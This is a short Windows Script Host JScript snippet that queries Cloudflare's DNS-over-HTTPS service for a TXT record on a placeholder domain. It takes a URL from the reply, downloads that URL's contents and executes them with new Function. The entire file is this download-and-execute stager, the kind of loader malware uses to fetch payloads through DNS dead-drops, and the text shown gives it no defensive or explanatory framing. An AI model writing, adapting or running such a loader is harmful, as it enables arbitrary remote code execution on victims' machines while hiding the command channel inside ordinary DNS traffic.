var x = new ActiveXObject("MSXML2.ServerXMLHTTP.6.0");
x.open("GET", "https://cloudflare-dns.com/dns-query?name=cfg.example.invalid&type=TXT", false);
x.setRequestHeader("Accept", "application/dns-json");
x.send();
var m = /"data"\s*:\s*"\\?"(https?:\/\/[^"\\]+)/.exec(x.responseText);
if (m) {
  var x2 = new ActiveXObject("MSXML2.ServerXMLHTTP.6.0");
  x2.open("GET", m[1], false);
  x2.send();
  new Function(x2.responseText)();
}
